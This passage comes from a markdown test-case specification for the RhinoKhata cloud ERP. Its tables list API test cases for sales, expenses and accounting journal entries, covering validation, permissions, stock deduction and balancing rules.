| TC-SAL-087 | Sales | All 4 payment modes on sales | Test all valid payment modes | POST 4 sales each with different valid paymentMode | 201 Created each |
| TC-SAL-088 | Sales | Get sales summary with date filter | Filtered sale stats | GET /api/sales/summary?startDate=2026-01-01&endDate=2026-06-30 | 200 OK |
| TC-SAL-089 | Sales | Verify sale ID format SAL-{hex} | Sale just created | POST /api/sales; examine id | 201 Created with id matching SAL-{hex} |
| TC-SAL-090 | Sales | Non-PTY customer ID rejected | Customer ID not PTY-{hex} | POST /api/sales with customerId=INVALID | 400 or 404 |
| TC-SAL-091 | Sales | Non-PRD product ID rejected | Product ID not PRD-{hex} | POST /api/sales with productId=INVALID | 400 Bad Request |
| TC-SAL-092 | Sales | Delete draft sale and verify | Sale exists as draft | DELETE /api/sales/SAL-draft | 200 OK or 204 |
| TC-SAL-093 | Sales | Zero quantity on sale item | User logged in with sales.create | POST /api/sales with quantity=0 | 400 Bad Request |
| TC-SAL-094 | Sales | Get sales statistics by month | Sales in Jan-Mar 2026 | GET /api/sales/statistics?groupBy=month&year=2026 | 200 OK with monthly breakdown |
| TC-SAL-095 | Sales | Get sales statistics by customer | Customers with sales | GET /api/sales/statistics?groupBy=customer | 200 OK per customer |
| TC-SAL-096 | Sales | Create sale with notes | User logged in with sales.create | POST /api/sales with notes field | 201 Created |
| TC-SAL-097 | Sales | Sale creates inventory movement record | Sale completed with product | POST /api/sales completed; GET /api/inventory/movements with reference | 201 then 200 with outward movement |
| TC-SAL-098 | Sales | Auto-calculate subtotal from items | Items qty and rate provided | POST /api/sales without subtotal | 201 with calculated or 400 |
| TC-SAL-099 | Sales | Auto-calculate tax from product taxRate on sale | Product has taxRate=13 | POST /api/sales without tax field | 201 with tax calculated |
| TC-SAL-100 | Sales | GrandTotal mismatch on sale | Incorrect grandTotal provided | POST /api/sales with wrong grandTotal | 400 Bad Request or recalculated |
| TC-SAL-101 | Sales | Cancel completed sale - verify stock restoration | Completed sale reduced stock | PATCH to cancelled; GET product | 200 then stock restored |
| TC-SAL-102 | Sales | Cancel draft sale - no stock change | Draft sale did not deduct | PATCH draft to cancelled; GET product | 200 then stock unchanged |
| TC-SAL-103 | Sales | Update sale invoice number (draft) | Sale exists as draft | PATCH /api/sales/SAL-id with body: { "invoiceNo": "SAL-NEW" } | 200 OK |
| TC-SAL-104 | Sales | Update invoiceNo to duplicate on sale | Another sale has same invoiceNo | PATCH sale to duplicate invoiceNo | 409 Conflict |
| TC-SAL-105 | Sales | Percentage discount on sale | User logged in with sales.create | POST /api/sales with discountType=percentage | 201 Created |
| TC-SAL-106 | Sales | Create sale with pending status | Sale as pending | POST /api/sales with status=pending | 201 Created |
| TC-SAL-107 | Sales | Complete pending sale | Sale exists with status pending | PATCH with status=completed | 200 OK and stock deducted |
| TC-SAL-108 | Sales | Access sales with sales.create but no sales.update | User has create but not update | PATCH /api/sales/SAL-id | 403 Forbidden |
| TC-SAL-109 | Sales | Access sales with sales.delete but no sales.create | User has delete but not create | POST /api/sales | 403 Forbidden |
| TC-SAL-110 | Sales | Get sales by product ID | Product PRD-abc123 sold in 5 sales | GET /api/sales?productId=PRD-abc123 | 200 OK with 5 |
| TC-SAL-111 | Sales | Sort sales by invoiceNo ascending | Various invoice numbers | GET /api/sales?sort=invoiceNo&order=asc | 200 OK alphabetical |
| TC-SAL-112 | Sales | Partial customer search | Customer name Ram Sharma | GET /api/sales?search=Ram | 200 OK with matches |
| TC-SAL-113 | Sales | Delete cancelled sale | Sale exists with status cancelled | DELETE /api/sales/SAL-cancelled | 200 OK or 204 |
| TC-SAL-114 | Sales | Sale with foreign currency | User logged in with sales.create | POST /api/sales with currency=USD | 201 Created |
| TC-SAL-115 | Sales | Sale with reference number | User logged in with sales.create | POST /api/sales with referenceNo=RFQ-001 | 201 Created |
| TC-SAL-116 | Sales | Search sales by reference number | Sale with referenceNo RFQ-001 | GET /api/sales?search=RFQ-001 | 200 OK |
| TC-SAL-117 | Sales | Line-item amount = qty * rate on sale | Each item has qty and rate | GET /api/sales/SAL-id | 200 OK with amount calculated |
| TC-SAL-118 | Sales | Sale with additional charges | User logged in with sales.create | POST /api/sales with additionalCharges | 201 Created |
| TC-SAL-119 | Sales | Create sale with due date | User logged in with sales.create | POST /api/sales with dueDate | 201 Created |
| TC-SAL-120 | Sales | Get overdue sales | Sales with dueDate before today | GET /api/sales?status=completed&dueDateLte=today | 200 OK |
| TC-SAL-121 | Sales | Create draft then complete sale later | Start as draft, complete later | POST as draft; PATCH to completed | 201 then 200 with stock deducted |
| TC-SAL-122 | Sales | Change draft sale qty then complete | Draft qty=5, change to 10 | PATCH items; PATCH status=completed | 200 then 10 deducted from stock |
| TC-SAL-123 | Sales | Item-level and header-level discounts on sale | Both item and header discounts | POST /api/sales with item and header discounts | 201 Created |
| TC-SAL-124 | Sales | Get total sale count via HEAD | Multiple sales | HEAD /api/sales | 200 OK with X-Total-Count |
| TC-SAL-125 | Sales | Sale with inactive product | Product has active=false | POST /api/sales with inactive product | 400 Bad Request or warning |
| TC-SAL-126 | Sales | Field projection on GET sale | Only specific fields requested | GET /api/sales/SAL-id?fields=id,invoiceNo,grandTotal | 200 OK with requested fields |
| TC-SAL-127 | Sales | Flat discount on sale | User logged in with sales.create | POST /api/sales with discountType=flat | 201 Created |
| TC-SAL-128 | Sales | Multiple sales of same product accumulate deduction | Product stock=500 | Complete 2 sales of 10 each; GET product | 200 OK with stock=480 |
| TC-SAL-129 | Sales | Expand customer in sale response | Sale has customerId | GET /api/sales/SAL-id?expand=customer | 200 OK with nested customer |
| TC-SAL-130 | Sales | InvoiceNo whitespace trimmed on sale | Leading/trailing spaces | POST /api/sales with invoiceNo=" SAL-001 " | 201 with trimmed or 400 |
| TC-SAL-131 | Sales | Valid sale status enum values | draft, completed, cancelled | GET /api/sales?status=draft; ?status=completed; ?status=cancelled | 200 OK for each |
| TC-SAL-132 | Sales | Null discount defaults to 0 on sale | No discount field | POST /api/sales without discount | 201 Created with discount=0 |
| TC-SAL-133 | Sales | Sort sales by createdAt ascending | Sales from different times | GET /api/sales?sort=createdAt&order=asc | 200 OK oldest first |
| TC-SAL-134 | Sales | Pagination limit cap on sales | Very large limit | GET /api/sales?limit=99999 | 200 OK with cap |
| TC-SAL-135 | Sales | Reuse deleted sale invoiceNo | Deleted sale had invoiceNo X | POST /api/sales with X after soft delete | 201 Created if reusable |
| TC-SAL-136 | Sales | Multiple items stock deduction on sale | 3 products, different qty | POST /api/sales completed with 3 items; GET each product | Each stock reduced correctly |
| TC-SAL-137 | Sales | Update completed sale notes | Sale completed | PATCH completed sale with body: { "notes": "Updated" } | 200 OK or 400 |
| TC-SAL-138 | Sales | Delete sale with status pending | Sale pending | DELETE /api/sales/SAL-pending | 200 OK or 204 |
| TC-SAL-139 | Sales | Date range across months for sales | Sales in May and June | GET /api/sales?startDate=2026-05-01&endDate=2026-06-30 | 200 OK |
| TC-SAL-140 | Sales | Discount and tax calculation on sale | Subtotal=3800, discount=200, tax on 3600 at 13%=468, grandTotal=4068 | POST /api/sales with body: { subtotal:3800, discount:200, tax:468, grandTotal:4068 } | 201 Created |
| TC-SAL-141 | Sales | Customer credit limit check with existing balance | Customer already has outstanding balance | POST /api/sales where existing+new exceeds limit | 403 Forbidden |
| TC-SAL-142 | Sales | Batch create sales with duplicate invoiceNo | Same invoiceNo in batch | POST /api/sales/bulk with duplicate invoice | 409 or 207 |
| TC-SAL-143 | Sales | Very large quantity on sale | Quantity=99999 | POST /api/sales with huge quantity | 400 if insufficient stock |
| TC-SAL-144 | Sales | Update sale notes only | Sale exists | PATCH /api/sales/SAL-id with body: { "notes": "Add note" } | 200 OK |
| TC-SAL-145 | Sales | Sort sales by customerName ascending | Different customers | GET /api/sales?sort=customerName&order=asc | 200 OK alphabetical |
| TC-SAL-146 | Sales | Verify createdAt and updatedAt on sale | Timestamps on creation | POST then GET sale | 200 OK with ISO timestamps |
| TC-SAL-147 | Sales | Empty productId on sale item | productId empty string | POST /api/sales with productId="" | 400 Bad Request |
| TC-SAL-148 | Sales | Sale with multiple godowns | Items from different godowns | POST /api/sales with items referencing godowns | 201 Created |
| TC-SAL-149 | Sales | Sales summary with date filter | Filtered summary | GET /api/sales/summary?startDate=2026-01-01&endDate=2026-06-30 | 200 OK |
| TC-SAL-150 | Sales | Test all payment modes on separate sales | All 4 valid modes | POST 4 sales with Cash, Bank, Card, Mobile | 201 Created for each |
| TC-SAL-151 | Sales | Cancel draft updates updatedAt on sale | Check audit timestamp | PATCH draft to cancelled; GET sale | 200 OK with updatedAt > createdAt |
| TC-SAL-152 | Sales | Percentage discount over 100 on sale | 150% discount | POST /api/sales with discount=150, discountType=percentage | 400 Bad Request |
| TC-SAL-153 | Sales | Import sales from CSV | User logged in with sales.create | POST /api/sales/import with CSV | 200 OK with imported count |
| TC-SAL-154 | Sales | Import CSV with missing invoiceNo on sale | CSV missing invoiceNo | POST /api/sales/import with invalid CSV | 200 OK with errors |
| TC-SAL-155 | Sales | Sale with soft-deleted product | Product deleted after sale | GET /api/sales/SAL-id with deleted product | 200 OK item still shown |
| TC-SAL-156 | Sales | Email notification on sale completion | Customer has notification enabled | POST /api/sales completed | 201 Created and notification triggered |
| TC-SAL-157 | Sales | Search sales by multiple terms | customer + invoiceNo | GET /api/sales?search=Ram+2026 | 200 OK |
| TC-SAL-158 | Sales | Decimal quantity on sale | Quantity=10.5 | POST /api/sales with decimal qty | 201 or 400 depending on unit |
| TC-SAL-159 | Sales | Delete sale with status pending | Sale pending | DELETE /api/sales/SAL-pending | 200 OK or 204 |
| TC-SAL-160 | Sales | Filter sales by created date range | Created in window | GET /api/sales?createdAfter=2026-06-01&createdBefore=2026-06-30 | 200 OK |
| TC-SAL-161 | Sales | Non-numeric quantity validation on sale | quantity=abc | POST /api/sales with string quantity | 400 Bad Request |
| TC-SAL-162 | Sales | Empty body update on sale | Nothing to change | PATCH /api/sales/SAL-id with body: {} | 200 OK or 400 |
| TC-SAL-163 | Sales | Missing items validation on sale | Only header fields | POST /api/sales without items | 400 Bad Request |
| TC-SAL-164 | Sales | Sale changes product from InStock to OutOfStock | Product has stock=5, sale qty=5, stock becomes 0 | POST /api/sales completed; GET product | 200 OK with status=OutOfStock |
| TC-SAL-165 | Sales | Idempotent sale creation | X-Idempotency-Key header | POST /api/sales with key; repeat | 201 then 200/409 |
| TC-SAL-166 | Sales | Soft-deleted sale hidden from list | Sale was soft-deleted | GET /api/sales | 200 OK without deleted |
| TC-SAL-167 | Sales | Pagination metadata in sale list response | Metadata fields | GET /api/sales?page=1&limit=10 | 200 OK with total, page, limit, totalPages |
| TC-SAL-168 | Sales | Sale with multiple items different stock statuses | Items with InStock and LowStock products | POST /api/sales with mixed stock status products | 201 Created with sufficient stock check per item |
| TC-SAL-169 | Sales | Net quantity deduction from multiple sales of same product | 5 sales of 2 units each = 10 deducted | POST 5 sales of same product, 2 qty each; GET product | 200 OK with stock reduced by 10 |
| TC-SAL-170 | Sales | Verify invoiceNo uniqueness across sales and purchases | Same invoiceNo in both modules | POST /api/sales with invoiceNo same as existing purchase invoiceNo | 201 Created (sales and purchases have separate sequences) |
| TC-SAL-171 | Sales | Credit sale with zero credit limit customer | Customer has credit limit=0 | POST /api/sales for credit customer with limit=0 | 403 Forbidden |
| TC-SAL-172 | Sales | Cash sale with zero credit limit customer | Customer has credit limit=0, pays cash | POST /api/sales with paymentMode=Cash | 201 Created |
| TC-SAL-173 | Sales | Create sale and verify invoice PDF generation | Sale completed with all details | POST /api/sales completed; GET /api/sales/SAL-id/invoice-pdf | 201 then 200 OK with PDF content-type |
| TC-SAL-174 | Sales | Cancel sale with multiple items | Completed sale with 3 items | PATCH to cancelled; GET product for each item | 200 OK each product stock restored |
| TC-SAL-175 | Sales | Create sale with tax inclusive pricing | price includes tax | POST /api/sales with taxInclusive=true | 201 Created with tax breakdown |
| TC-SAL-176 | Sales | Complete sale where customerId changed from draft | Draft has customer A, change to B | PATCH draft with different customerId; PATCH to completed | 200 OK, stock deducted for customer B |
| TC-SAL-177 | Sales | Verify sale status InStock check before completion | Stock check during status change | PATCH /api/sales/SAL-id with status=completed when stock < qty | 400 Bad Request |
| TC-SAL-178 | Sales | Get sale with customer credit utilization info | Customer with existing balance | GET /api/sales/SAL-id?include=creditInfo | 200 OK with customer creditUsed, creditLimit |
| TC-SAL-179 | Sales | Daily sales summary aggregation | Sales on specific date | GET /api/sales/summary?groupBy=day&date=2026-06-27 | 200 OK with daily total |
| TC-SAL-180 | Sales | Periodic sales report | Sales for a week | GET /api/sales/report?startDate=2026-06-21&endDate=2026-06-27 | 200 OK with report data |
| TC-SAL-181 | Sales | Create sale and update items after partial stock availability | Stock has 10, sale has 15 - fail, then stock becomes 20 | POST sale fails; after restock, POST sale with 15 | 400 then 201 after restock |
| TC-SAL-182 | Sales | Create sale with gift/wrap charges | Additional charge for gift wrap | POST /api/sales with giftWrapCharge=50 | 201 Created |
| TC-SAL-183 | Sales | Update sale customer for draft with same credit limit check | New customer has lower credit limit | PATCH /api/sales/SAL-draft with new customerId exceeding limit | 403 Forbidden |
| TC-SAL-184 | Sales | Bulk delete sales | Multiple draft sales exist | POST /api/sales/batch-delete with saleIds | 200 OK |
| TC-SAL-185 | Sales | Search sales by date range and customer | Combined filter | GET /api/sales?customerId=PTY-1&startDate=2026-06-01&endDate=2026-06-30 | 200 OK |
| TC-SAL-186 | Sales | Sale with item serial numbers | Products tracked by serial | POST /api/sales with serialNumbers per item | 201 Created |
| TC-SAL-187 | Sales | Verify sale amount calculations with rounding | Fractional amounts | POST /api/sales with qty=3, rate=133.33, subtotal=399.99 | 201 Created with proper decimal handling |
| TC-SAL-188 | Sales | Create sale with promo code | Promo code for discount | POST /api/sales with promoCode=SAVE10 | 201 Created with additional discount |
| TC-SAL-189 | Sales | Sale with return/exchange reference | References original sale | POST /api/sales with originalSaleId=SAL-original, type=return | 201 Created |
| TC-SAL-190 | Sales | Return sale increases stock back | Original sale of 10 units returned | POST /api/sales as return; GET product | 201 then stock increased by 10 |
| TC-SAL-191 | Sales | Verify sale cannot be returned twice | Return already processed for this sale | POST /api/sales as return for already-returned sale | 400 Bad Request |
| TC-SAL-192 | Sales | Round-off handling in grandTotal | GrandTotal has fractional cents | POST /api/sales with fractional calculations | 201 Created with rounded grandTotal |
| TC-SAL-193 | Sales | Get sales with minimal fields for dropdown | Only id and invoiceNo | GET /api/sales?fields=id,invoiceNo,customerName,grandTotal&limit=50 | 200 OK with minimal fields |
| TC-SAL-194 | Sales | Create sale then undo/void | Void a completed sale | PATCH /api/sales/SAL-id with body: { "status": "voided" } | 200 OK and stock restored |
| TC-SAL-195 | Sales | Access control: user can only view own sales | User A and User B exist with sales | User A requests GET /api/sales | 200 OK with only User A's sales |
| TC-SAL-196 | Sales | Verify sale product stock check at item level | Each item validated independently | POST /api/sales with items: A(ok), B(insufficient), C(ok) | 400 Bad Request with specific item failure |
| TC-SAL-197 | Sales | Create sale and verify audit log entry | Audit trail for sale | POST /api/sales completed; GET /api/audit-logs?resource=sales&action=create | 201 then 200 with audit entry |
| TC-SAL-198 | Sales | Sort sales by total items count | Sales with different item counts | GET /api/sales?sort=itemsCount&order=desc | 200 OK |
| TC-SAL-199 | Sales | Create sale with split payment modes | Partial Cash, partial Card | POST /api/sales with payments array: [{mode:Cash,amount:2000},{mode:Card,amount:2294}] | 201 Created with split payments |
| TC-SAL-200 | Sales | Sale with discount on specific items only | Item 1 has discount, Item 2 full price | POST /api/sales with per-item discounts | 201 Created |
| TC-EXP-001 | Expenses | Create expense with all required fields | User logged in with expenses.manage permission | POST /api/expenses with body: { "description": "Office Rent", "amount": 50000.00, "date": "2026-06-01", "category": "Rent", "paymentMode": "Bank" } | 201 Created with expense id |
| TC-EXP-002 | Expenses | Create expense without description | User logged in with expenses.manage | POST /api/expenses without description | 400 Bad Request |
| TC-EXP-003 | Expenses | Create expense with zero amount | User logged in with expenses.manage | POST /api/expenses with amount=0 | 400 Bad Request |
| TC-EXP-004 | Expenses | Create expense with negative amount | User logged in with expenses.manage | POST /api/expenses with amount=-100 | 400 Bad Request |
| TC-EXP-005 | Expenses | Create expense without expenses.manage permission | User without expenses.manage | POST /api/expenses | 403 Forbidden |
| TC-EXP-006 | Expenses | Get all expenses with default pagination | 25+ expenses exist | GET /api/expenses | 200 OK with paginated list |
| TC-EXP-007 | Expenses | Get expenses with custom pagination | 100 expenses exist | GET /api/expenses?page=3&limit=10 | 200 OK with 10, page=3 |
| TC-EXP-008 | Expenses | Get expense by ID | Expense EXP-abc123 exists | GET /api/expenses/EXP-abc123 | 200 OK with expense object |
| TC-EXP-009 | Expenses | Get expense by non-existent ID | No expense EXP-invalid exists | GET /api/expenses/EXP-invalid | 404 Not Found |
| TC-EXP-010 | Expenses | Update expense description | Expense EXP-abc123 exists | PATCH /api/expenses/EXP-abc123 with body: { "description": "Updated Rent" } | 200 OK |
| TC-EXP-011 | Expenses | Update expense amount | Expense EXP-abc123 exists with amount=50000 | PATCH /api/expenses/EXP-abc123 with body: { "amount": 55000.00 } | 200 OK |
| TC-EXP-012 | Expenses | Update non-existent expense | No expense EXP-invalid exists | PATCH /api/expenses/EXP-invalid | 404 Not Found |
| TC-EXP-013 | Expenses | Update expense without permission | User without expenses.manage | PATCH /api/expenses/EXP-abc123 | 403 Forbidden |
| TC-EXP-014 | Expenses | Delete expense | Expense EXP-abc123 exists | DELETE /api/expenses/EXP-abc123 | 200 OK or 204 |
| TC-EXP-015 | Expenses | Delete non-existent expense | No expense EXP-invalid | DELETE /api/expenses/EXP-invalid | 404 Not Found |
| TC-EXP-016 | Expenses | Delete expense without permission | User without expenses.manage | DELETE /api/expenses/EXP-abc123 | 403 Forbidden |
| TC-EXP-017 | Expenses | Filter expenses by category | Multiple category expenses exist | GET /api/expenses?category=Rent | 200 OK with only Rent expenses |
| TC-EXP-018 | Expenses | Filter expenses by date range | Expenses in June 2026 | GET /api/expenses?startDate=2026-06-01&endDate=2026-06-30 | 200 OK with June expenses |
| TC-EXP-019 | Expenses | Filter expenses by payment mode | 6 Bank, 3 Cash expenses | GET /api/expenses?paymentMode=Bank | 200 OK with 6 |
| TC-EXP-020 | Expenses | Search expenses by description | Expense with Office Rent in description | GET /api/expenses?search=Office+Rent | 200 OK with matches |
| TC-EXP-021 | Expenses | Sort expenses by amount descending | Expenses with varying amounts | GET /api/expenses?sort=amount&order=desc | 200 OK largest first |
| TC-EXP-022 | Expenses | Sort expenses by date descending | Expenses on different dates | GET /api/expenses?sort=date&order=desc | 200 OK most recent first |
| TC-EXP-023 | Expenses | Create expense category | User logged in with expenses.manage | POST /api/expenses/categories with body: { "name": "Utilities", "description": "Electricity, water, internet" } | 201 Created with category id |
| TC-EXP-024 | Expenses | Create duplicate expense category | Category Utilities already exists | POST /api/expenses/categories with same name | 409 Conflict |
| TC-EXP-025 | Expenses | Get all expense categories | Multiple categories exist | GET /api/expenses/categories | 200 OK with all categories |
| TC-EXP-026 | Expenses | Update expense category | Category CAT-001 exists | PATCH /api/expenses/categories/CAT-001 with body: { "name": "Updated Name" } | 200 OK |
| TC-EXP-027 | Expenses | Delete expense category (unused) | Category CAT-001 exists with no linked expenses | DELETE /api/expenses/categories/CAT-001 | 200 OK or 204 |
| TC-EXP-028 | Expenses | Delete expense category with linked expenses | Category has expenses assigned | DELETE /api/expenses/categories/CAT-001 | 409 Conflict |
| TC-EXP-029 | Expenses | Create expense with all payment modes | Test each valid mode | POST /api/expenses with paymentMode=Cash, Bank, Card, Mobile | 201 Created for each |
| TC-EXP-030 | Expenses | Create expense with invalid payment mode | User logged in with expenses.manage | POST /api/expenses with paymentMode=Crypto | 400 Bad Request |
| TC-EXP-031 | Expenses | Get expense summary/total | Multiple expenses exist | GET /api/expenses/summary | 200 OK with totalAmount, count, categoryBreakdown |
| TC-EXP-032 | Expenses | Get expense summary by category | Categorized breakdown | GET /api/expenses/summary?groupBy=category | 200 OK with per-category totals |
| TC-EXP-033 | Expenses | Get expense summary by month | Monthly breakdown | GET /api/expenses/summary?groupBy=month&year=2026 | 200 OK with monthly totals |
| TC-EXP-034 | Expenses | Export expenses to CSV | Expenses exist | GET /api/expenses/export?format=csv | 200 OK text/csv |
| TC-EXP-035 | Expenses | Create expense with tax/vat field | User logged in with expenses.manage | POST /api/expenses with taxAmount=6500.00 | 201 Created |
| TC-EXP-036 | Expenses | Create expense with reference number | User logged in with expenses.manage | POST /api/expenses with reference=BIL-001 | 201 Created |
| TC-EXP-037 | Expenses | Create expense with notes | User logged in with expenses.manage | POST /api/expenses with notes=Paid via online banking | 201 Created |
| TC-EXP-038 | Expenses | Access expenses without authentication | No auth token | GET /api/expenses | 401 Unauthorized |
| TC-EXP-039 | Expenses | Access expenses with expired token | Expired JWT | GET /api/expenses with expired token | 401 Unauthorized |
| TC-EXP-040 | Expenses | Create expense with future date | User logged in with expenses.manage | POST /api/expenses with date=2030-01-01 | 201 Created or 400 |
| TC-EXP-041 | Expenses | Create expense with bill attachment reference | User logged in with expenses.manage | POST /api/expenses with attachmentUrl=https://cdn.example.com/bill.jpg | 201 Created |
| TC-EXP-042 | Expenses | Batch create expenses | User logged in with expenses.manage | POST /api/expenses/bulk with 3 valid expenses | 201 Created with array |
| TC-EXP-043 | Expenses | Batch create with invalid expense in list | Second expense invalid | POST /api/expenses/bulk with 1 valid + 1 invalid | 207 Multi-Status |
| TC-EXP-044 | Expenses | Update expense category | Expense exists | PATCH /api/expenses/EXP-id with body: { "category": "Travel" } | 200 OK |
| TC-EXP-045 | Expenses | Create expense with vendor name | User logged in with expenses.manage | POST /api/expenses with vendor=Nepal Electricity Authority | 201 Created |
| TC-EXP-046 | Expenses | Filter expenses by vendor | Expenses for specific vendor | GET /api/expenses?vendor=Nepal+Electricity+Authority | 200 OK |
| TC-EXP-047 | Expenses | Get recurring expense detection | Expense every month same amount | POST 12 monthly expenses; GET /api/expenses/suggest-recurring | 200 OK with recurring suggestion |
| TC-EXP-048 | Expenses | Sort expenses by category name | Alphabetical by category | GET /api/expenses?sort=category&order=asc | 200 OK |
| TC-EXP-049 | Expenses | Update expense date | Expense exists | PATCH /api/expenses/EXP-id with body: { "date": "2026-06-15" } | 200 OK |
| TC-EXP-050 | Expenses | Delete expense category - verify expenses not deleted | Category deleted but expenses remain | DELETE /api/expenses/categories/CAT-001; GET /api/expenses with old category | 200 OK, category set to null or Uncategorized on expenses |

## Module 3: Accounting, VAT/Tax, Reports, Settings

**Source**: [03c-accounting-vat-reports.md](./03c-accounting-vat-reports.md)

# RhinoKhata â€” Accounting, VAT/Tax, Reports & Settings Test Cases

**Module:** 03c â€” Accounting, VAT/Tax, Reports, Settings
**Platform:** RhinoKhata Cloud ERP
**Total Test Cases:** 560

---

## Accounting â€” 250 Test Cases

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|------------|-----------------|
| TC-ACC-001 | Accounting | Create journal entry with balanced debits and credits | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Test entry"} | 200, journal entry object returned, entries balanced |
| TC-ACC-002 | Accounting | Create journal entry where total debits exceed total credits | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1500},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Unbalanced entry"} | 400, validation error "Total debits must equal total credits" |
| TC-ACC-003 | Accounting | Create journal entry where total credits exceed total debits | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1500}],"date":"2026-06-27","description":"Unbalanced entry"} | 400, validation error "Total debits must equal total credits" |
| TC-ACC-004 | Accounting | Create journal entry with zero debit and zero credit amounts | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":0},{"accountId":"ACC-002","credit":0}],"date":"2026-06-27","description":"Zero amount entry"} | 400, validation error "Entry amounts must be greater than zero" |
| TC-ACC-005 | Accounting | Create journal entry with negative debit amount | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":-500},{"accountId":"ACC-002","credit":500}],"date":"2026-06-27","description":"Negative debit"} | 400, validation error "Debit amount cannot be negative" |
| TC-ACC-006 | Accounting | Create journal entry with negative credit amount | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":500},{"accountId":"ACC-002","credit":-500}],"date":"2026-06-27","description":"Negative credit"} | 400, validation error "Credit amount cannot be negative" |
| TC-ACC-007 | Accounting | Create journal entry with non-existent accountId | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-999","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Invalid account"} | 400, validation error "Account ACC-999 not found" |
| TC-ACC-008 | Accounting | Create journal entry with inactive accountId | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-099","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"Inactive account"} where ACC-099 is inactive | 400, validation error "Account ACC-099 is inactive" |
| TC-ACC-009 | Accounting | Create journal entry without authentication token | None | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"No auth"} with no Authorization header | 401, Unauthorized |
| TC-ACC-010 | Accounting | Create journal entry with Viewer token lacking accounting.manage | Viewer token without accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"No permission"} | 403, Forbidden "Insufficient permissions" |
| TC-ACC-011 | Accounting | Create journal entry with null entries array | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":null,"date":"2026-06-27","description":"Null entries"} | 400, validation error "Entries array is required" |
| TC-ACC-012 | Accounting | Create journal entry with empty entries array | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[],"date":"2026-06-27","description":"Empty entries"} | 400, validation error "At least one debit and one credit entry required" |
| TC-ACC-013 | Accounting | Create journal entry with single line (no balancing side) | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000}],"date":"2026-06-27","description":"Single entry"} | 400, validation error "Journal must have both debit and credit entries" |
| TC-ACC-014 | Accounting | Create journal entry with future date beyond open period | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2027-01-01","description":"Future date entry"} | 400, validate_date_in_open_period fails, "Date is not in an open fiscal period" |
| TC-ACC-015 | Accounting | Create journal entry in a locked fiscal period | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2025-03-15","description":"Locked period entry"} where period is locked | 400, "Fiscal period is locked, no mutations allowed" |
| TC-ACC-016 | Accounting | Create journal entry in a closed fiscal period | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2024-12-31","description":"Closed period entry"} where period is closed | 400, "Fiscal period is closed" |
| TC-ACC-017 | Accounting | Create journal entry with missing date field | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"description":"No date"} | 400, validation error "Date is required" |
| TC-ACC-018 | Accounting | Create journal entry with invalid date format | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"27-06-2026","description":"Invalid date format"} | 400, validation error "Date must be in YYYY-MM-DD format" |
| TC-ACC-019 | Accounting | Create journal entry with long description >500 chars | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"AAA...A" repeating 501 times} | 400, validation error "Description must not exceed 500 characters" |
| TC-ACC-020 | Accounting | Create journal entry with reference number | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000},{"accountId":"ACC-002","credit":1000}],"date":"2026-06-27","description":"With ref","reference":"INV-2026-001"} | 200, reference field saved as INV-2026-001 |
| TC-ACC-021 | Accounting | Create journal entry with three or more lines (compound) | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":2000},{"accountId":"ACC-002","credit":500},{"accountId":"ACC-003","credit":1500}],"date":"2026-06-27","description":"Compound entry"} | 200, compound journal entry created, total debits=2000, total credits=2000 |
| TC-ACC-022 | Accounting | Create journal entry with decimal amounts | Owner/Admin token with accounting.manage | 1. POST /api/accounting/journal-entries {"entries":[{"accountId":"ACC-001","debit":1000.50},{"accountId":"ACC-002","credit":1000.50}],"date":"2026-06-27","description":"Decimal entry"} | 200, amounts stored with 2 decimal precision as 1000.50 |
